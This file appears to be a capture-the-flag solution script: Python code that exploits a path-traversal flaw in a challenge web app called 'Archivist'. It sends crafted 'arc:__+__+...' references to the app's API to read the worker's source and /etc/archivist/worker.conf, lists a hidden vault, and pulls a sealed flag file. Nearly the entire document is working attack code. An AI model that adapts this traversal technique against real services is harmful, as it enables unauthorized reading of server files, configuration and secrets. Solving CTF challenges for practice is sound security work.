#!/usr/bin/env python3
"""Archivist: the reference validator allows locator classes, and the fetch
worker (reached through `arc:__+__+...`) can read outside the corpus root.
Reading /proc/self/cwd/worker.py and /etc/archivist/worker.conf gives the
preservation class and its FTP endpoint; the vault listing (a directory URL)
shows pending/queue.txt, which names every sealed retention class.
"""
import json
import sys
import urllib.request

BASE = sys.argv[1] if len(sys.argv) > 1 else "http://web.ctf.yogosha.com:8006"


def fetch(ref):
    body = json.dumps({"ref": ref}).encode()
    req = urllib.request.Request(BASE + "/api/references", data=body,
                                 headers={"Content-Type": "application/json"})
    try:
        with urllib.request.urlopen(req, timeout=30) as r:
            meta = json.loads(r.read())
    except urllib.error.HTTPError as e:
        meta = json.loads(e.read())
    if not meta.get("id"):
        return None, meta
    with urllib.request.urlopen(
            BASE + "/api/references/%s/raw" % meta["id"], timeout=30) as r:
        return r.read(), meta


def main():
    # 1. worker source + config, two levels above ARCHIVE_ROOT
    for path in ("arc:__+__+proc+self+cwd+worker.py",
                 "arc:__+__+etc+archivist+worker.conf"):
        blob, _ = fetch(path)
        if blob:
            print("### " + path)
            print(blob.decode(errors="replace"))
    # 2. vault: the class name comes from worker.conf (preservation_class).
    cls = "pv66d45990"
    listing, _ = fetch(cls + ":")
    print("### vault listing")
    print(listing.decode(errors="replace"))
    queue, _ = fetch(cls + ":pending/queue.txt")
    print(queue.decode(errors="replace"))
    # 3. permanent sealed class (incident 7731) holds the disclosure token
    blob, _ = fetch(cls + ":sealed/RC-7731-JC86G0/flag.txt")
    print("FLAG:", blob.decode().strip())


if __name__ == "__main__":
    main()
